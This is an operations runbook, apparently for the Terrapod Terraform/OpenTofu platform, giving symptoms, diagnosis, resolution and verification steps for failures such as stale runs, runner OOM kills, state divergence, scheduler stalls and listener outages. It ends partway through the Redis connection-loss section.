# Operational Runbooks

Failure-scenario runbooks for Terrapod operators. Each runbook covers: **Symptoms**, **Diagnosis**, **Resolution**, and **Verification**.

For metric queries, see [monitoring.md](monitoring.md). For state recovery, see [disaster-recovery.md](disaster-recovery.md). For deployment configuration, see [deployment.md](deployment.md).

---

## Stale Run (Errored After Timeout)

A run is marked "stale" by the reconciler when it has been in `planning` or `applying` status with no Job status update for longer than `staleTimeoutSeconds` (default: 1 hour).

### Symptoms

- Run shows status `errored` with message "Run stale — no Job status for >X:XX:XX"
- Workspace remains locked after run errors
- `terrapod_runs_terminal_total{status="errored"}` increasing

### Diagnosis

1. **Check if the runner Job exists:**
   ```bash
   kubectl get jobs -n <runner-ns> -l run-id=<run-id>
   ```

2. **Check if the Job's pod was scheduled:**
   ```bash
   kubectl get pods -n <runner-ns> -l job-name=<job-name>
   kubectl describe pod <pod-name> -n <runner-ns>
   ```

3. **Check the reconciler is running:**
   ```promql
   rate(terrapod_scheduler_task_executions_total{task="run_reconciler"}[5m])
   ```
   If zero, see [Scheduler Stall](#scheduler-stall).

4. **Check if any listener is online for the pool:**
   ```bash
   # Via API
   curl -H "Authorization: Bearer $TOKEN" \
     https://<terrapod>/api/v1/agent-pools/<pool-id>/listeners
   ```
   If no listeners, see [Listener Offline](#listener-offline).

5. **Check listener logs for the `check_job_status` event:**
   ```logql
   {namespace="<ns>", pod=~"terrapod-listener.*"} |= "check_job_status" |= "<run-id>"
   ```

### Resolution

1. **Unlock the workspace, if it is locked.** Runs never take the workspace lock, so a lock here was set by a person or a CLI and a run ending does not release it. Check `lock-reason` and `locked-by` on the workspace (`GET /api/v1/workspaces/<ws-id>`, or the Lock Status card in the UI) and confirm whoever holds it is done before forcing it:
   ```bash
   curl -X POST -H "Authorization: Bearer $TOKEN" \
     -H "Content-Type: application/vnd.api+json" \
     https://<terrapod>/api/tfe/v2/workspaces/<ws-id>/actions/force-unlock
   ```

2. **Clean up the orphaned Job** (if it still exists):
   ```bash
   kubectl delete job <job-name> -n <runner-ns>
   ```

3. **Investigate root cause** — common causes:
   - **Node scheduling failure**: Pod stuck in `Pending` (insufficient resources, taints, node selector mismatch)
   - **Listener offline**: No listener to relay Job status back to the API
   - **Network partition**: Listener cannot reach the API to POST status updates
   - **Job completed but status not reported**: Redis may have evicted the status key before reconciler read it

4. **Re-queue the run** by creating a new run on the workspace.

### Verification

- New run completes successfully
- `terrapod_scheduler_task_executions_total{task="run_reconciler",status="success"}` is incrementing
- Workspace lock state is correct

---

## Drift Run Exceeded Max Duration

A drift detection run was errored by the reconciler because it spent longer than `runners.driftMaxDurationSeconds` (default: 30 min) in `planning`. Distinct from the generic stale timeout — the listener and runner pod were both healthy; the underlying `tofu plan` was simply taking too long for a background plan-only check.

### Symptoms

- Workspace's Drifted/Errored badge in the workspace list shows `drift-status: errored`
- The linked drift run's `error_message` reads `Drift run exceeded max duration (1800s)`
- Listener and runner pods for the drift run were healthy at the time of failure (no `stale` or `launch-timeout` message)

### Diagnosis

The typical underlying cause is a refresh path that talks to a rate-limited upstream — e.g. the `integrations/github` provider refreshing dozens of `github_repository` / `github_branch_protection` resources, or a Vault provider reading a long secret list. Confirm by looking at the run's plan log: if the last activity is a `Refreshing state...` line and no `Plan: ...` summary, the plan was wedged in refresh, not the drift cap itself misbehaving.

### Resolution

Two reasonable options depending on whether the slow refresh is expected:

1. **Slow plan is expected** — raise the cap. `runners.driftMaxDurationSeconds: 3600` (or higher) in Helm values, then `helm upgrade`. Set to `0` to disable the cap entirely.
2. **Slow plan is not expected** — investigate the refresh path itself. Common fixes: shrink the workspace by splitting it; configure a stricter provider page-size; add a provider-level cache (e.g. github_repository data sources reading the same repo from multiple resources).

### Verification

- A new drift cycle completes within the cap
- `drift-status` returns to `no_drift` (or `drifted` if there's real drift to report)
- The Errored badge clears on the workspace list

---

## Runner OOM-Killed (#430)

A runner Job was killed by Kubernetes because its container exceeded its memory limit (`2 × workspace.resource_memory`). This usually shows up after a provider schema grows or a workspace acquires a lot more managed resources than it had when `resource_memory` was first set.

### Symptoms

- Run status `errored` with one of:
  - `Runner OOM-killed (peak memory N.NN Gi). Workspace resource_memory is XGi; limit is 2× that. Increase resource_memory + retry.`
  - `Runner killed (SIGKILL, exit 137) without an explicit K8s reason. Most likely OOM…`
- Run detail page shows the **Resource usage** panel with a red `OOM-killed` or `Killed (likely OOM)` badge
- AI plan summary (if enabled) is marked `skipped — runner exited abnormally (oom|killed)`
- No plan log uploaded, or only a partial log

### Diagnosis

1. **Confirm the failure mode** — open the Run detail page. The Resource usage panel shows peak memory next to the workspace's request + limit. If the memory bar is solid red, this is a true OOM.
2. **Check the runner_exit_status** — `oom` is definitive (we read it from `container.state.terminated.reason == "OOMKilled"`). `killed` is "exit 137 with no reason" — usually still OOM, but the pod was GCed before the listener could capture the terminated state; could also be a node-level eviction (e.g. spot instance preemption).
3. **Look at workload-shape changes** — has the workspace grown? `terraform state list | wc -l` against the latest applied state version, compared to a known-good run from before the OOM started happening.
4. **For `killed` runs, rule out preemption** — check node events around the run's `apply_started_at`. If the node disappeared (spot instance, autoscaler scale-down), it's not strictly OOM and the workspace is sized correctly; the run can be retried on a stable node.

### Resolution

**For true OOMs (`oom` status):**

1. Bump `resource_memory` on the workspace. UI: workspace settings. API: `PATCH /api/tfe/v2/workspaces/{id}` with `data.attributes.resource-memory`.
2. The limit auto-derives as `2 × request`, so doubling the request doubles the limit.
3. Re-queue the run (Retry button on the Run detail page).
4. After the new run succeeds, re-check the Resource usage panel — the bar should be in amber (80–95%) or green (<80%). If it's still red, bump again.

**Rule of thumb**: set `resource_memory` to ~50% above typical peak. Anything tracking ≥95% is one provider-schema change away from OOMing.

**For ambiguous `killed` runs:**

- If multiple consecutive runs `killed` at the same workspace, treat as OOM and bump `resource_memory` anyway.
- If only one isolated `killed` and the node is gone, it was preemption — retry as-is.

### Verification

- New run completes successfully
- Resource usage panel shows memory bar in green or amber, not red
- `runner_exit_status` is `clean` on the successful run (visible in the API response, not currently rendered in UI)

---

## Why did my run fail? (reading a run's error message)

From 1.7, an errored run's error message says why it failed, not just `Runner exited with code 1` (#1631). The runner sends its own account of the failure when it exits, and the API keeps it as the run's `error-message`, followed by the exit code.

### Symptoms and what they mean

- **`Error: <summary> (on <file> line <n>)`**, up to three of them, then `Runner exited with code 1`: tofu (or terraform) itself failed during init, plan or apply. These are tofu's own `Error:` summaries with their locations; the full diagnostic, including the detail lines, is in the run's plan or apply log.
- **`<point> hook failed (hook=<name>, rc=<n>)`**: an [execution hook](execution-hooks.md) exited non-zero. The hook's output is in the log. A `post_apply` failure means the apply and the state upload succeeded, and only the hook failed.
- **`configuration archive unusable: …`**: see [Configuration archive is unusable](#configuration-archive-is-unusable) below.
- **`binary download failed: …`**: the runner could not fetch the tofu/terraform binary from the binary cache. See [Storage Errors](#storage-errors), and check the version exists.
- **`orchestrator crashed — see the run log for the traceback`**: an unexpected error in the runner. The exception is in the log, deliberately not in the message.
- **Just `Runner exited with code N`**: no reason was available. Either the runner image predates 1.7, or the failure happened before the runner could report. Read the plan or apply log.
- **OOM / killed**: these keep their own messages; see [Runner OOM-Killed](#runner-oom-killed-430).

### Resolution

Fix what the message names, then queue a new run. The message only ever carries tofu's diagnostic summaries, never their detail lines, and is capped at 2,000 characters. If you need more, the log has it.

### Configuration archive is unusable

**Symptom**: the run fails with `configuration archive unusable: the configuration archive for run … is not a readable tar.gz after 3 download(s) …` (#1600). The runner downloaded the configuration three times, and it was not a usable gzipped tarball each time.

**Diagnosis**: the archive stored for this configuration version is damaged or is not an archive. For example, an upload was cut short, or something that is not a tarball was uploaded in its place. The message names the size and the first bytes it saw.

**Resolution**: **retrying the run does not help**. A retry uses the same configuration version, so it downloads the same damaged archive. Build a new configuration version instead:
- **VCS workspaces**: push a commit, or queue a run from the UI. Terrapod never stores a truncated VCS archive, and a new run fetches the configuration again.
- **CLI-driven**: run `tofu plan` / `terraform plan` again, which uploads a new configuration version.
- **API**: create and upload a new configuration version.

---

## A run will not start: the code could not be fetched

**Symptom**: `POST` to create a run — or pressing a run button — fails, and **no
run appears**. The response names the repository and the ref, ends with
`Nothing was created`, and carries git's own message.

Starting a run on a commit that has no configuration version yet fetches the
code from VCS **inside the request**. That is the only step that can fail this
way; once a run exists, a fetch problem shows up as a failed run instead and
belongs under [Why did my run fail?](#why-did-my-run-fail-reading-a-runs-error-message).

### Which status you get, and what it means

| Status | Meaning | What to do |
|---|---|---|
| **422** | The credential cannot reach the repository, or it does not exist, or the server lacks a capability the fetch needs. A retry cannot help. | Check the connection's token and its scope, the repository URL and the branch. Note that providers deliberately answer `Repository not found` for a private repository a token cannot see, so "not found" and "no access" look the same — check access first, since that is the likelier of the two. |
| **422**, naming the ref | The remote will not serve the ref you asked for. | Check the `vcs-ref`, or the workspace's branch, against what the remote actually has. If it is a commit SHA, the other possible cause is a server with `uploadpack.allowAnySHA1InWant` disabled — git uses one message for both, which is why the response names both. |
| **422**, with no further guidance | A git failure Terrapod does not recognise. | Read git's own message in the detail; it is reproduced verbatim with the credential stripped. This is deliberately **not** reported as a provider outage: before #2493 an unrecognised message answered `502 … try again` with the upstream-failure header, which sent operators after an outage that was usually a mistyped ref. |
| **502** | A transient failure on the provider's side. | Try again. One retry already happened for the step where this is most common (see below), so a 502 means it failed twice. |
| **504** | The fetch exceeded its timeout. | Try again. A very large repository fetched over a slow link can genuinely need more than one attempt; if it is repeatable, narrow the workspace's `working_directory` and `trigger_prefixes` so less of the tree is fetched. |

**Before 2.0 all three were a bare `500 Internal Server Error`**, with the git
error only in the API's own log (#2471) — indistinguishable from a Terrapod bug.
If you see a 500 from run creation, that is a defect worth reporting rather than
something to diagnose here.

### A one-off `Repository not found` that then works

This one is worth knowing because it reads like a permissions problem and is
not. The fetch happens in two steps: a partial clone that takes the commit and
its trees, then a checkout that lazily pulls the file contents it needs from the
provider. A failure in that **second** step has been observed answering
`Repository not found` on a repository the first step had just read
successfully, with the same sequence working minutes later.

Terrapod treats a failure there as transient for exactly that reason, and
**retries it once** before giving up. So:

- a `Repository not found` at **422** came from the first step, and is a real
  access or configuration problem;
- the same words at **502** came from the second step and failed twice. Try
  again before changing anything.

### Nothing falls back to older code

A failed fetch creates no run, and Terrapod will **not** start the run against
the last code that did fetch successfully. That is deliberate: every available
fallback amounts to applying code nobody asked for, which is worse than not
running. The same rule governs run triggers, where reusing whichever
configuration version happened to be newest once applied unmerged code from an
open pull request.

So the resolution is always to fix the cause and start the run again — there is
nothing stale to clear out, and no partial state to undo.

---

## A Webhook or Run-Task Callback Stopped Being Delivered

**New in 1.7**, and the one upgrade that can break a working configuration
without anyone changing it.

### Symptoms

- A notification webhook that delivered fine on 1.6 stops after the upgrade.
- A run task's stage sits at `unreachable`, or a notification's delivery log
  shows a refusal naming an address.
- The endpoint is on `127.0.0.1`, a `localhost` name, or `169.254.x`.

### Diagnosis

Terrapod now bounds where a user-supplied URL may point
([Notifications → Where a webhook may point](notifications.md#where-a-webhook-may-point)).
**Loopback and link-local are always refused**, whatever the configuration:
loopback addresses the API server's own surfaces from inside its trust
boundary, and link-local holds the cloud instance-metadata endpoint. Private
space (RFC1918) is **not** refused unless
`api.config.outbound_requests.block_private_addresses` is `true`, so an
in-cluster or corporate-network endpoint keeps working.

The refusal is recorded as an ordinary failed delivery, and the message names
the address and which allow-list would permit it — so the log tells you what
to add rather than failing silently.

### Resolution

If the endpoint is intended, exempt it in values and upgrade:

```yaml
api:
  config:
    outbound_requests:
      allowed_hosts: ["metrics.internal"]   # exact hostnames, no wildcards
      allowed_cidrs: ["10.42.0.0/16"]       # or a whole network
```

The allow-lists override even the always-refused ranges, so a deliberate
loopback or link-local receiver can be named here. If the endpoint is *not*
intended, this is the guard doing its job: repoint the webhook.

Behind an egress proxy, a URL whose host is a name is handed to the proxy
without being resolved, so the proxy is where egress policy applies; a literal
address is still judged here.

### Verification

Send a test delivery from the workspace's notification configuration, or
re-run the run task. A successful delivery, or a stage that leaves
`unreachable`, confirms it.

---

## State Diverged

The runner entrypoint marks a workspace as "state diverged" when an `apply` succeeds (infrastructure changed) but the state file upload to object storage fails. This is a critical situation — real infrastructure has changed but Terrapod's state doesn't reflect it.

### Symptoms

- Workspace shows `state_diverged = true` in the API
- Run shows status `errored` with a state upload failure message
- Runner Job logs show `STATE UPLOAD FAILED` followed by `POST .../state-diverged`

### Diagnosis

1. **Confirm the divergence:**
   ```bash
   curl -H "Authorization: Bearer $TOKEN" \
     https://<terrapod>/api/tfe/v2/workspaces/<ws-id> | jq '.data.attributes["state-diverged"]'
   ```

2. **Check the runner Job logs.** Job and pod names embed a *hash* of the run
   id rather than the id itself (#2209), so find them by label instead of
   constructing one:
   ```bash
   kubectl get pods -n <runner-ns> -l terrapod.io/run-id=<run-uuid>
   kubectl logs job/<job-name> -n <runner-ns>
   ```
   Or via Loki, using the pod name from the command above. Loki carries
   `namespace` and `pod` labels rather than the Kubernetes object's own labels,
   so `terrapod.io/run-id` cannot be used as a selector there:
   ```logql
   {namespace="<runner-ns>", pod=~"<pod-name>.*"} |= "state"
   ```

3. **Check object storage health:**
   ```promql
   rate(terrapod_storage_errors_total[5m])
   ```
   See [Storage Errors](#storage-errors) if elevated.

4. **Check if the state file was partially uploaded:**
   Look for the state key in object storage:
   ```bash
   # S3
   aws s3 ls s3://<bucket>/state/<workspace-id>/
   # Azure
   az storage blob list --container-name <container> --prefix state/<workspace-id>/
   ```

### Resolution

1. **If the state file exists in storage** (partial upload succeeded):
   - Download it, verify it's valid JSON, and re-upload via the API
   - Clear the diverged flag by uploading a new state version

2. **If no state file was uploaded:**
   - Run `terraform state pull` locally against the real infrastructure to regenerate state
   - Upload the recovered state via:
     ```bash
     curl -X POST -H "Authorization: Bearer $TOKEN" \
       -H "Content-Type: application/vnd.api+json" \
       -d '{"data":{"type":"state-versions","attributes":{"serial":<next-serial>,"md5":"<md5>","lineage":"<lineage>"}}}' \
       https://<terrapod>/api/tfe/v2/workspaces/<ws-id>/state-versions
     ```
   - Then upload the state content to the returned upload URL

3. **Clear the diverged flag** — uploading a new state version automatically clears `state_diverged`.

For detailed state recovery procedures, see [disaster-recovery.md](disaster-recovery.md).

### Every apply's state upload is refused with 409 after a rollback

Before v1.7.1 and v1.6.5, rolling back a state version, or uploading state manually, stored the file under a new serial without changing the `serial` recorded inside it. The engine computes its next serial from the file, so a later apply could land on a serial that already existed. The upload was then refused with `409 State version serial already exists`, the apply had already changed infrastructure, and the same thing happened on every following run.

The fix stops new occurrences. A workspace already in that condition recovers with one rollback, on a release with the fix:

1. **Confirm the mismatch.** For the workspace's newest state version, compare the serial on the row with the serial inside the file:
   ```bash
   curl -s -H "Authorization: Bearer $TOKEN" \
     "https://<terrapod>/api/v2/workspaces/<ws-id>/current-state-version" | jq '.data.attributes.serial'
   curl -sL -H "Authorization: Bearer $TOKEN" \
     "$(curl -s -H "Authorization: Bearer $TOKEN" https://<terrapod>/api/v2/workspaces/<ws-id>/current-state-version \
        | jq -r '.data.attributes["hosted-state-download-url"]')" | jq '.serial'
   ```
   A row serial higher than the file's serial is this condition.
2. **Roll back to the current version.** `POST /api/terrapod/v1/state-versions/<current-sv-id>/actions/rollback`. The new version has the same content with matching serials. No resources change.
3. **Reconcile what the failed applies did.** Resources those applies created or destroyed are not in state. Run a plan and read it before applying: import resources that exist but are missing from state (`import {}` blocks), and let resources state still lists but that were destroyed be removed by the next apply.

### Verification

- `state_diverged` is `false` on the workspace
- A new plan-only run shows no unexpected changes (state matches reality)

---

## Planned Run Auto-Discarded (Stale Plan)

A run sitting in `planned` (waiting for a confirm) was automatically moved to `discarded` — this is **expected behaviour**, not a fault. Terrapod invalidates a saved plan once it can no longer be applied safely, so a stale plan can never apply outdated config.

### Symptoms

- A `planned` run flips to `discarded` without anyone clicking Discard.
- The run carries a `discard-reason`, e.g. `state changed since plan (serial 6 -> 7)`, `cloud identity configuration changed since plan (aws, vault.eu)`, or `plan expired after 3600s`.
- A confirm attempt (`POST /api/tfe/v2/runs/{id}/actions/apply`) returns **409** with the same reason.

### Diagnosis

Three guards discard stale plans, evaluated in this order — whichever fires first supplies the reason:

1. **State drift (always on, #647)** — the workspace's state version advanced (a newer apply, a rollback, or a manual/CLI state upload) *after* this run was planned, so the plan was computed against an older state. Reason: `state changed since plan (serial N -> M)`.
2. **Cloud identity drift (#1901)** — the [per-workspace cloud identity](cloud-identity.md) this run would present is no longer the one its plan was reviewed under, because the deployment catalogue (`api.config.auth.oidc_issuer.audiences`) or the workspace's own `oidc-audiences` override moved in between. Reason: `cloud identity configuration changed since plan (aws, vault.eu)` — the targets are named, because "something moved" would not tell anyone which. Only fires for a workspace that mints at all.
3. **Plan expiry (opt-in, #646)** — the workspace sets `plan-expiry-seconds` and the plan is older than that TTL. Reason: `plan expired after <N>s`. Off unless configured per workspace.

#### Reading the cloud-identity reason

This is the **only operator-visible signal** that the identity moved: a run's resolved
`oidc-audiences` and the targets it actually minted for are not exposed on the API, so the
`discard-reason` string is all there is. Two scoping rules make it less alarming than it looks:

- **It compares only the targets this run actually minted for**, not everything the workspace
  is configured for. The configured map is the *merged* view and carries deployment-wide
  catalogue entries a workspace may never use, so comparing against all of it would mean one
  catalogue edit refusing every pending apply in the fleet — including runs whose own identity
  had not moved at all.
- **A target the catalogue has *gained* since the plan is deliberately not a cause.** The mint
  reads the run's own snapshot, so a newly added target yields no token at apply exactly as it
  yielded none at plan; the identity the apply would present is unchanged, so there is nothing
  to refuse.

A fleet-wide audience change — a [bulk update](api-reference.md#bulk-workspace-operations) of
`oidc-audiences`, or an edit to the Helm catalogue — is therefore the usual cause of several
of these at once. That is working as intended: re-plan, and the new runs pick up the current
configuration.

In-flight `confirmed`/`applying` runs are never discarded; only waiting `planned`/`pending`/`queued` apply-capable runs are. Plan-only/speculative/drift runs are exempt.

### Resolution

- **This is normal** — just **re-plan** (queue a new run) and confirm that one. The new plan reflects current state.
- If plan expiry is firing too aggressively for a workspace with a slow human approval loop, raise or clear `plan-expiry-seconds` on that workspace (it is per-workspace; unset = no time-based expiry).

### Verification

- The freshly queued run reaches `planned` against the current state serial and applies cleanly.

---

## Scheduler Stall

All background tasks (reconciler, VCS poller, drift detection, audit retention) are coordinated via the distributed scheduler using Redis. If the scheduler stalls, no periodic tasks run across any replica.

### Symptoms

- Runs stuck in `planning`/`applying` indefinitely (reconciler not running)
- VCS changes not detected (poller not running)
- Drift checks stopped
- `terrapod_scheduler_task_executions_total` flat for all tasks

### Diagnosis

1. **Check scheduler metrics:**
   ```promql
   rate(terrapod_scheduler_task_executions_total[10m])
   ```
   Should show non-zero for `run_reconciler`, `vcs_poll`, `drift_check`, `audit_retention`.

2. **Check Redis scheduler keys:**
   ```bash
   kubectl exec -it <redis-pod> -n <ns> -- redis-cli
   # List all scheduler keys
   KEYS tp:sched:*
   # Check if a task is stuck in "running" state
   GET tp:sched:run_reconciler:running
   TTL tp:sched:run_reconciler:running
   # Check last execution time
   GET tp:sched:run_reconciler:last
   ```

3. **Check API pod logs for scheduler errors:**
   ```logql
   {namespace="<ns>", pod=~"terrapod-api.*"} |= "scheduler" |= "error"
   ```

4. **Check Redis connectivity:**
   ```bash
   kubectl exec -it <api-pod> -n <ns> -- python -c "
   import asyncio, redis.asyncio as redis
   async def check():
       r = redis.from_url('$REDIS_URL')
       print(await r.ping())
   asyncio.run(check())
   "
   ```

### Resolution

1. **If a task's "running" key is stuck** (TTL expired but key persists due to Redis issue):
   ```bash
   kubectl exec -it <redis-pod> -n <ns> -- redis-cli DEL tp:sched:run_reconciler:running
   ```

2. **If Redis is unreachable**, see [Redis Connection Loss](#redis-connection-loss).

3. **If API pods are healthy but scheduler isn't running**, restart the API pods:
   ```bash
   kubectl rollout restart deployment/terrapod-api -n <ns>
   ```

### Verification

- `terrapod_scheduler_task_executions_total` resumes incrementing
- Runs in `planning`/`applying` start transitioning again
- Check `/health` endpoint returns healthy for both `db` and `redis`

---

## Listener Offline

When no listener is available in a pool, runs cannot be claimed or executed. Queued runs accumulate.

### Symptoms

- Runs stuck in `queued` status indefinitely
- No listeners shown in pool detail page or API
- `terrapod_listener_heartbeats_total` flat for the pool
- Listener pods may be in CrashLoopBackOff or not running

### Diagnosis

1. **Check listener pod status:**
   ```bash
   kubectl get pods -n <ns> -l app.kubernetes.io/component=listener
   kubectl describe pod <listener-pod> -n <ns>
   ```

2. **Check listener logs:**
   ```bash
   kubectl logs <listener-pod> -n <ns> --tail=100
   ```
   Or via Loki:
   ```logql
   {namespace="<ns>", pod=~"terrapod-listener.*"} |= "error"
   ```

3. **Check Redis for listener data:**
   ```bash
   kubectl exec -it <redis-pod> -n <ns> -- redis-cli
   SMEMBERS tp:pool_listeners:<pool-id>
   # For each listener ID:
   HGETALL tp:listener:<listener-id>
   TTL tp:listener:<listener-id>
   ```

4. **Check certificate expiry:**
   Listener logs will show "certificate expired" if the certificate wasn't renewed. The renewal happens at 50% of validity.

5. **Check SSE connectivity:**
   Listener connects to `GET /api/v1/listeners/{id}/events` via SSE. If the connection is being dropped:
   ```logql
   {namespace="<ns>", pod=~"terrapod-listener.*"} |= "SSE" |= "disconnect"
   ```

### Resolution

1. **If pods are crashing**, check logs for the root cause:
   - **Certificate errors**: Delete the listener's emptyDir (pod restart will re-join with new certs)
   - **Connection refused**: Verify the API service is reachable from the listener namespace
   - **Join token expired/revoked**: Create a new join token and update the listener's `TERRAPOD_JOIN_TOKEN`

2. **If pods are running but not appearing as listeners**, check that:
   - The join token is valid: `curl -X POST .../agent-pools/join`
   - Redis is reachable from the API (listener data is stored in Redis by the API)

3. **Force re-join** by restarting the listener deployment:
   ```bash
   kubectl rollout restart deployment/terrapod-listener -n <ns>
   ```

### Verification

- Listener appears in `GET /api/v1/agent-pools/<pool-id>/listeners`
- `terrapod_listener_heartbeats_total{pool_id="..."}` incrementing
- `terrapod_listener_identity_ready` gauge is 1
- Queued runs start being claimed

---

## Run Queue Backlog

Runs are accumulating in `pending` or `queued` status faster than they can be processed.

### Symptoms

- Growing number of runs in `pending`/`queued` status
- Users report long wait times before plans start
- Workspace locks held for extended periods

### Diagnosis

1. **Count queued runs:**
   ```bash
   curl -H "Authorization: Bearer $TOKEN" \
     "https://<terrapod>/api/v1/admin/runs?filter[status]=queued" | jq '.meta.pagination.total-count'
   ```

2. **Check that each listener is alive.** The listeners endpoint reports liveness
   rather than load — `status` is derived from the last heartbeat and the
   certificate, and is one of `online`, `offline` or `cert-expired`:

   ```bash
   curl -H "Authorization: Bearer $TOKEN" \
     https://<terrapod>/api/v1/agent-pools/<pool-id>/listeners | \
     jq '.data[] | {name: .attributes.name, status: .attributes.status}'
   ```

   The occupancy figures a listener reports are not on this document, but they are
   not unobtainable: they arrive with every heartbeat and are published on the
   pool's SSE channel, which is what the agent-pool page in the UI renders.

3. **Read occupancy, and know what each source counts.** The three answers below
   disagree with each other by design, so comparing them without knowing why
   wastes time in an incident.

   The listener exports a gauge of the runner Jobs occupying the namespace it
   launches into:

   ```promql
   max(terrapod_listener_active_runs)
   ```

   Three things to know before acting on it. It counts the **runner** namespace
   (`listener.runnerNamespace`), which is deliberately not the listener's own
   namespace in a hardened install. It carries **no pool label**, and every
   replica reports the same namespace-wide figure — so `max` is right and `sum`
   multiplies by `listener.replicas`. And it is refreshed once per heartbeat
   (`listener.heartbeatInterval`, default 60s) and **keeps its last value when a
   reading fails**, so while the Kubernetes API is unreachable — the next step — it shows a
   plausible, stale, too-low number. If the query returns nothing at all, the
   chart's scrape is off by default — `api.config.metrics.podMonitor.enabled`.

   Or count the Jobs directly:

   ```bash
   kubectl get jobs -n <runner-namespace> \
     -l app.kubernetes.io/component=runner \
     -o jsonpath='{range .items[*]}{.metadata.name}{"\t"}{.status.active}{"\n"}{end}'
   ```

   **This count is not the admission figure and is normally higher than it.**
   Admission ignores a Job that is being deleted, one that has finished but not
   yet been reaped (`runners.ttlSecondsAfterFinished` governs how long those
   linger in `kubectl`, and **not** whether they hold a slot — they do not), and
   one that has had no pod for more than a minute, which is how a Job blocked by
   a `ResourceQuota` stops holding a slot.
   `kubectl` shows all of them. So a count above `listener.maxConcurrent` is the
   expected reading, not a broken cap. Note also that the label is on the
   **Jobs**; runner *pods* carry `terrapod.io/run-id` and `terrapod.io/phase`
   instead, so carrying this selector into the scheduling step below returns nothing.

   `listener.maxConcurrent` is scoped to the **runner namespace**, not to the
   pool: two pools sharing one namespace share one ceiling and each other's
   occupancy. It is not multiplied by `listener.replicas`, though a Job created by
   one replica is visible to the next list rather than instantly, so the real
   bound with several replicas is `maxConcurrent + listener.replicas - 1`.

4. **Rule out admission failing closed.** This is a backlog cause with no other
   symptom: when the listener cannot list Jobs it refuses to claim rather than
   risk over-admitting, and meanwhile it heartbeats normally, `/ready` answers
   200, and the gauge holds its last value. The queue simply stops draining.

   ```bash
   kubectl logs -n <namespace> -l app.kubernetes.io/component=listener --tail=200 \
     | grep -E 'occupancy unknown|admission will fail closed'
   ```

   Either line means the listener is reaching the Kubernetes API and not getting
   an answer — check its RBAC for `jobs: list` in the runner namespace, and the
   apiserver's own health. It recovers by itself once the list succeeds.

5. **Check for scheduling issues on runner Jobs:**
   ```bash
   kubectl get pods -n <runner-ns> --field-selector=status.phase=Pending
   kubectl describe pod <pending-pod> -n <runner-ns>
   ```

6. **Check node resources:**
   ```bash
   kubectl top nodes
   kubectl describe nodes | grep -A 5 "Allocated resources"
   ```

### Resolution

1. **Raise the pool's concurrency ceiling** — this is the knob, not replicas:
   ```yaml
   # Helm values. POOL-WIDE: every listener replica admits against the same
   # namespace-wide count, so adding replicas does NOT add concurrency.
   listener:
     maxConcurrent: 6   # was 3
   ```
   On a **fixed-capacity** pool, check `(maxConcurrent + replicas - 1) × per-workspace
   requests` still fits node allocatable before raising it, or the extra runner Jobs
   simply sit **Pending** and error after `runners.launchTimeoutSeconds`. See
   [Deployment → Sizing runner concurrency](deployment.md#sizing-runner-concurrency-on-a-fixed-resource-cluster).

2. **Scale up cluster nodes** if runner Jobs can't be scheduled due to resource
   exhaustion — and raise `maxConcurrent` with them, since the ceiling is what
   bounds admission, not the available capacity.

   Scaling `listener.replicas` is for **availability and claim latency**, not
   throughput: every replica shares the one `maxConcurrent` ceiling.

3. **Reduce per-workspace resources** if Jobs are requesting more than needed:
   Update `resource_cpu` and `resource_memory` on workspaces via the API.

4. **A completed Job is not consuming a slot, so the TTL is not the lever.**
   This step used to say to lower `runners.ttlSecondsAfterFinished` "if completed
   Jobs are consuming scheduler slots". They are not: `_job_occupies_a_slot`
   answers **no** for a terminal Job — "the controller is done with it" — so a
   reaped Job and an unreaped one admit identically and the TTL changes only how
   long one stays visible in `kubectl`.

   It is worth knowing because the cross-reference above made it look checked.
   If the count you are reading is higher than `maxConcurrent`, see the note in
   step 1: `kubectl` shows Jobs admission ignores, and that is the expected
   reading rather than a broken cap.

   **What does hold a slot** is a Job with a pod — running, Pending or
   unschedulable — plus one created in the last minute whose pod does not exist
   yet. So an unschedulable Job IS occupancy, which is the scheduling path
   below, not a cleanup problem.

### Verification

- Queued run count decreasing
- New runs are claimed within seconds of queueing
- `terrapod_listener_active_runs` is below `maxConcurrent` (note it counts Jobs
  occupying the namespace, so a Pending or unschedulable Job is included — a
  value pinned at the ceiling with nothing executing means Jobs cannot be
  scheduled, not that the pool is busy)

---

## DB Pool Exhaustion

The API server's SQLAlchemy connection pool is exhausted, causing requests to timeout or fail.

### Symptoms

- API returns 500 errors or times out
- `/health` endpoint returns unhealthy for `db`
- `terrapod_db_errors_total` increasing
- API logs show "QueuePool limit" or "TimeoutError" from SQLAlchemy

### Diagnosis

1. **Check health endpoint:**
   ```bash
   curl https://<terrapod>/api/tfe/v2/ping
   curl http://<api-pod-ip>:8000/health
   ```

2. **Check API logs for pool errors:**
   ```logql
   {namespace="<ns>", pod=~"terrapod-api.*"} |= "QueuePool" or |= "TimeoutError" or |= "pool"
   ```

3. **Check active DB connections:**
   ```sql
   SELECT count(*), state FROM pg_stat_activity
   WHERE datname = 'terrapod' GROUP BY state;
   ```

4. **Check pool configuration:**
   Current defaults: `pool_size=10`, `max_overflow=20`, `pool_timeout=30s`.
   Effective max connections per replica = `pool_size + max_overflow` = 30.

### Resolution

1. **Increase pool size** in Helm values:
   ```yaml
   api:
     config:
       database:
         pool_size: 20
         max_overflow: 40
   ```

2. **Check for connection leaks** — ensure no SSE endpoints use `Depends(get_db)` (this holds connections for the entire SSE stream lifetime).

3. **Scale API replicas** to distribute connection load:
   ```bash
   kubectl scale deployment/terrapod-api -n <ns> --replicas=<N>
   ```
   Note: total connections = `replicas * (pool_size + max_overflow)`. Ensure PostgreSQL `max_connections` can accommodate this.

4. **Enable pool_pre_ping** (default: `true`) to detect stale connections early.

### Verification

- `/health` returns healthy
- `terrapod_db_errors_total` rate drops to zero
- API response times return to normal

---

## Redis Connection Loss

Redis is the backbone for sessions, the scheduler, listener data, and live log streaming. A Redis outage has broad impact.

### Symptoms

- All user sessions invalidated (users redirected to login)
- Scheduler stalls (see [Scheduler Stall](#scheduler-stall))
- Listener registrations lost (see [Listener Offline](#listener-offline))
- Live log streaming stops
- `/health` endpoint returns unhealthy for `redis`
- `terrapod_redis_errors_total` increasing

### Diagnosis

1. **Check Redis connectivity from API pods:**
   ```bash
   kubectl exec -it <api-pod> -n <ns> -- python -c "
   import asyncio, redis.asyncio as redis
   async def check():
       r = redis.from_url('$REDIS_URL')
       print(await r.ping())
   asyncio.run(check())
   "
   ```

2. **Check Redis pod/service status:**
   ```bash
   kubectl get pods -n <ns> -l app=redis
   kubectl describe svc <redis-service> -n <ns>
   ```

3. **For ElastiCache/managed Redis**, check the cloud provider console for:
   - Failover events
   - Memory pressure (evictions)
